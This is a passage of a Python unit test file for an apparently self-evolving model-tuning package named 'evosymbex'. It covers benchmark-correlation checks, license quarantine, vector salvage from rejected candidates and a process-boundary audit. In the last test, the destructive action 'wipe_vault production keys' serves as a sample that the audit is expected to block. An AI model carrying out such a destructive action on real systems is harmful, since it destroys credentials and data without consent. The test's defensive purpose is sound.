        self.assertEqual(bridge["tritone_count"], 1)
        self.assertEqual(bridge["recommended_strategy"], "ORTHOGONAL_CHANNEL_LORA_COEVOLUTION")
        self.assertEqual(len(bridge["co_evolution_quartet"]["pitch_classes"]), 4)
        self.assertFalse(bridge["benchmark_is_complete_truth"])
        self.assertEqual(len(bridge["agls_432_seal"]), 64)

        # 2. Cognitive Trap Guard (clean sovereign vs warning)
        ok_guard = assess_cognitive_trap_risk(
            {
                "holdout_pass_rate": 0.7262,
                "code_pass_rate": 0.5833,
                "json_pass_rate": 0.9167,
                "local_tool_calling_rate": 0.5833,
                "multilingual_dialogue_rate": 0.50,
                "system1_pass_rate": 0.9167,
            },
            vram_gb=2.602,
            vram_ceiling_gb=8.0,
            external_cloud_dependency=False,
        )
        self.assertEqual(ok_guard["trap_verdict"], "SOVEREIGN_UTILITY_ALIGNED")
        self.assertTrue(ok_guard["sovereign_plan_b_ready"])

        warn_guard = assess_cognitive_trap_risk(
            {"holdout_pass_rate": 0.95, "code_pass_rate": 0.40, "json_pass_rate": 0.40},
            vram_gb=18.5,
            vram_ceiling_gb=8.0,
            external_cloud_dependency=True,
        )
        self.assertEqual(warn_guard["trap_verdict"], "COGNITIVE_TRAP_WARNING")
        kinds = {t["kind"] for t in warn_guard["traps_detected"]}
        self.assertEqual(kinds, {"BENCHMARK_HYPE_SKEW", "LOCAL_VRAM_BLOAT", "CLOUD_VENDOR_LOCKIN"})

        # 3. Self-evolution DNA manifest
        dna = self_evolution_manifest()
        self.assertEqual(dna["organ_code"], "ЗКСЭ-432")
        self.assertFalse(dna["benchmark_is_complete_truth"])
        self.assertIn("avalon_multimodal_bridge", dna["co_evolution_partners"])
        self.assertIn("avalon_binocular_eye", dna["co_evolution_partners"])
        self.assertEqual(len(dna["agls_432_seal"]), 64)

    def test_v21_tritone_migration_sensory_lens_and_hygiene_gate(self) -> None:
        from evosymbex import (
            HarmonicLatticeCoupler,
            SensoryCoherenceLens,
            SovereignHygieneGate,
        )

        # 1. Empirical Broth v5 -> v6 tritone migration detection
        mig = HarmonicLatticeCoupler.detect_tritone_migration(
            [
                {"axis_a": "code_pass_rate", "axis_b": "multilingual_dialogue_rate", "r": -0.741},
                {"axis_a": "code_pass_rate", "axis_b": "json_pass_rate", "r": 0.12},
            ],
            [
                {"axis_a": "code_pass_rate", "axis_b": "multilingual_dialogue_rate", "r": 0.515},
                {"axis_a": "code_pass_rate", "axis_b": "json_pass_rate", "r": -0.783},
            ],
        )
        self.assertTrue(mig["migration_detected"])
        self.assertEqual(mig["recommended_action"], "ORTHOGONAL_SUBSPACE_MOE_SPLIT")
        self.assertEqual(mig["resolved_count"], 1)
        self.assertEqual(mig["emerged_count"], 1)
        self.assertFalse(mig["benchmark_is_complete_truth"])

        # 2. Binocular vision sensory coherence lens
        vis_ok = SensoryCoherenceLens.score_binocular_vision_state({
            "gaze_mode": "CONJUGATE_LOCKED",
            "vergence_strain": 0.0,
            "eyes_synchronized": True,
            "fovea_anchor": {"lofic_clipped_white_ratio": 0.01},
            "left_eye": {
                "luminance_forensics": {"contrast_ratio_est": 10.5, "clipped_white_ratio": 0.01},
                "color_fidelity": {"mean_saturation": 0.25},
                "defects": [],
            },
        })
        self.assertEqual(vis_ok["verdict"], "BINOCULAR_COHERENT")
        self.assertEqual(vis_ok["axes"]["conjugate_alignment"], 1.0)

        vis_bad = SensoryCoherenceLens.score_binocular_vision_state({
            "gaze_mode": "VERGENCE_SPLIT",
            "vergence_strain": 1.0,
            "eyes_synchronized": False,
            "left_eye": {"luminance_forensics": {"contrast_ratio_est": 1.5}, "defects": ["LOW_CONTRAST"]},
        })
        self.assertEqual(vis_bad["verdict"], "VERGENCE_OR_OPTICAL_ALERT")

        # 3. Acoustic cleanliness lens (continuous 20-20000 Hz, default 432.0 Hz)
        aud_432 = SensoryCoherenceLens.score_acoustic_cleanliness({
            "active_bands_count": 5,
            "synthetic_hiss_index": 0.0041,
            "sample_rate_hz": 48000,
            "tuning_hz": 432.0,
            "studio_cleanliness_verdict": "STUDIO_CLEAN",
            "defects": [],
        })
        self.assertEqual(aud_432["verdict"], "STUDIO_CLEAN_COHERENT")
        aud_440 = SensoryCoherenceLens.score_acoustic_cleanliness(
            {"active_bands_count": 5, "synthetic_hiss_index": 0.004, "sample_rate_hz": 48000, "defects": []},
            target_tuning_hz=440.0,
        )
        self.assertEqual(aud_440["target_tuning_hz"], 440.0)
        with self.assertRaises(ValueError):
            SensoryCoherenceLens.score_acoustic_cleanliness({}, target_tuning_hz=5.0)

        # 4. SSOT ABI + License Firewall + Delta standup planner
        hyg = SovereignHygieneGate.audit_ssot_and_license_hygiene(
            ssot_abi=43209,
            module_abi_readings={"server": 43209, "nightly": 43208},
            model_licenses={"Qwen3-VL-4B": "Apache-2.0", "YOLO-X": "AGPL-3.0", "YuE2": "CC-BY-NC-4.0"},
        )
        self.assertFalse(hyg["approved"])
        self.assertFalse(hyg["abi_congruent"])
        self.assertIn("nightly", hyg["abi_drifts"])
        self.assertIn("YOLO-X", hyg["quarantined_models"])
        self.assertIn("YuE2", hyg["quarantined_models"])
        self.assertIn("Qwen3-VL-4B", hyg["approved_models"])

        plan = SovereignHygieneGate.plan_delta_standup_checks(
            {"EYE": "aaa", "AUDIO": "bbb", "NAT": "ccc"},
            {"EYE": "aaa", "AUDIO": "bbb2", "NAT": "ccc"},
            {"EYE": "GREEN", "AUDIO": "GREEN", "NAT": "YELLOW"},
        )
        self.assertEqual(plan["skip_cached_green"], ["EYE"])
        self.assertEqual(plan["must_check"], ["AUDIO", "NAT"])

    def test_v22_phoenix_orthogonal_resurrection_and_inevitability(self) -> None:
        import tempfile
        from pathlib import Path
        from evosymbex import EvosymbexLedger, PhoenixReanimationEngine

        # 1. Single-donor Gram-Schmidt orthogonal legacy transfusion
        leg = PhoenixReanimationEngine.extract_orthogonal_legacy(
            champion_vec=[1.0, 0.0, 0.0, 0.0],
            dying_vec=[1.3, 0.4, 0.0, 0.0],
            champion_metrics={"code": 0.58, "ml": 0.33},
            dying_metrics={"code": 0.58, "ml": 0.75},
        )
        self.assertTrue(leg["transferred"])
        self.assertEqual(leg["lesson_type"], "ORTHOGONAL_ENERGY_TRANSFUSED")
        self.assertLess(leg["cosine_orthogonality"], 1e-6)
        self.assertIn("ml", leg["salvaged_axes"])

        # 2. Multi-vector graveyard resurrection (modeling Broth v6 R1/R3/R4)
        res = PhoenixReanimationEngine.resurrect_multi_vector_graveyard(
            champion_vec=[1.0, 0.2, 0.1, 0.0, 0.0, 0.0],
            champion_metrics={"code": 0.58, "json": 0.83, "ml": 0.58, "num": 0.75, "s1": 0.0, "tool": 0.25},
            dead_candidates=[
                {"id": "R1", "vector": [1.0, 0.2, 0.1, 0.9, 0.1, 0.0], "metrics": {"code": 0.58, "json": 0.83, "ml": 0.33, "num": 0.92, "s1": 0.83, "tool": 0.58}},
                {"id": "R3", "vector": [1.0, 0.2, 0.1, 0.1, 0.95, 0.0], "metrics": {"code": 0.58, "json": 0.75, "ml": 0.75, "num": 0.92, "s1": 0.83, "tool": 0.58}},
                {"id": "R4", "vector": [1.0, 0.2, 0.1, 0.0, 0.1, 0.9], "metrics": {"code": 0.33, "json": 0.83, "ml": 0.42, "num": 1.0, "s1": 0.92, "tool": 0.58}},
            ],
        )
        self.assertTrue(res["resurrected"])
        self.assertEqual(set(res["revived_donor_ids"]), {"R1", "R3", "R4"})
        self.assertGreaterEqual(res["orthogonal_basis_dim"], 3)
        self.assertLess(res["pairwise_max_abs_cosine"], 1e-6)
        self.assertFalse(res["benchmark_is_complete_truth"])

        # 3. Non-stagnation inevitability tiers
        t0 = PhoenixReanimationEngine.enforce_evolutionary_inevitability("a", 0, 0)
        t1 = PhoenixReanimationEngine.enforce_evolutionary_inevitability("a", 1, 0)
        t2 = PhoenixReanimationEngine.enforce_evolutionary_inevitability("a", 2, 1, available_dead_ends=2)
        t3 = PhoenixReanimationEngine.enforce_evolutionary_inevitability("a", 3, 2, available_dead_ends=2)
        self.assertEqual(t0["tier"], "STEADY_GROWTH")
        self.assertEqual(t1["tier"], "ADAPTIVE_NUDGE")
        self.assertEqual(t2["tier"], "MANDATORY_MUTATION")
        self.assertEqual(t2["mode"], "PHOENIX_ORTHOGONAL_TRANSFUSION")
        self.assertTrue(t2["passive_surrender_blocked"])
        self.assertEqual(t3["tier"], "INEVITABLE_DIMENSIONAL_LIFT")
        self.assertGreater(t3["pressure"], t2["pressure"])

        # 4. Ledger dead-end legacy harvesting
        with tempfile.TemporaryDirectory() as td:
            led = EvosymbexLedger(Path(td) / "ledger.json")
            led.record(
                problem_class="broth_tuning",
                title="R3 ml breakthrough",
                decision="REJECT_ROLLBACK",
                proposer_id="R3",
                fingerprint="fp_r3",
                baseline_metrics={"code": 0.58, "ml": 0.58, "json": 0.83},
                observed_metrics={"code": 0.58, "ml": 0.75, "json": 0.75},
                observed_outcome="json_dip",
                files_touched=["a.py"],
            )
            harv = led.harvest_dead_end_legacies("broth_tuning", {"code": 0.58, "ml": 0.58, "json": 0.83})
            self.assertEqual(harv["donor_count"], 1)
            self.assertIn("ml", harv["legacy_donors"][0]["salvaged_axes"])

    def test_22_v23_tri_engine_live_micro_evolution(self) -> None:
        from evosymbex import TriEngineLiveEvolver, __version__, self_evolution_manifest

        self.assertEqual(__version__, "2.3.0")
        proto = self_evolution_manifest()["self_evolution_protocol"]
        for name in ("synthesize_counter_tasks", "audit_process_boundary", "plan_on_the_fly_micro_evolution"):
            self.assertIn(name, proto)

        plan = TriEngineLiveEvolver.plan_on_the_fly_micro_evolution(
            episodes=[
                {"episode_id": "e1", "status": "FAILED_HYPOTHESIS", "axis": "open_world_honest_audit", "target_slot": "open_world_gui", "error_motif": "missed_low_light"},
                {"episode_id": "e2", "status": "FAILED_HYPOTHESIS", "axis": "open_world_honest_audit", "target_slot": "open_world_gui", "error_motif": "missed_low_light"},
                {"episode_id": "e3", "status": "VERIFIED_SOLVED", "axis": "optical_chiasm_json", "target_slot": "oko_forensics_s12", "error_motif": "none"},
            ],
            slot_scores={"oko_forensics_s12": 1.0, "open_world_gui": 0.75},
        )
        self.assertEqual(plan["action"], "RUN_TARGETED_SLOT_MICRO_PATCH")
        self.assertEqual(plan["target_slot"], "open_world_gui")
        self.assertTrue(plan["target_slot_only"])
        self.assertFalse(plan["full_model_retrain"])
        self.assertEqual(plan["counter_tasks"]["synthesized_count"], 1)
        self.assertFalse(plan["benchmark_is_complete_truth"])
        self.assertEqual(len(plan["agls_432_seal"]), 64)

        b_ok = TriEngineLiveEvolver.audit_process_boundary(
            "audit and clean_temp build artifacts", {"verified_source": True}, {"in_scope": True}
        )
        self.assertTrue(b_ok["allowed"])
        self.assertEqual(b_ok["verdict"], "ALLOW_VERIFIED")
        self.assertTrue(b_ok["over_refusal_prevented"])

        b_blk = TriEngineLiveEvolver.audit_process_boundary(
            "wipe_vault production keys", {"verified_source": False}, {"in_scope": True, "explicit_c1_consent": False}
        )
        self.assertFalse(b_blk["allowed"])
        self.assertEqual(b_blk["verdict"], "BLOCK_BOUNDARY_BREACH")
        self.assertIn("DESTRUCTIVE_WITHOUT_C1_CONSENT", b_blk["breach_signals"])


if __name__ == "__main__":
    unittest.main(verbosity=2)
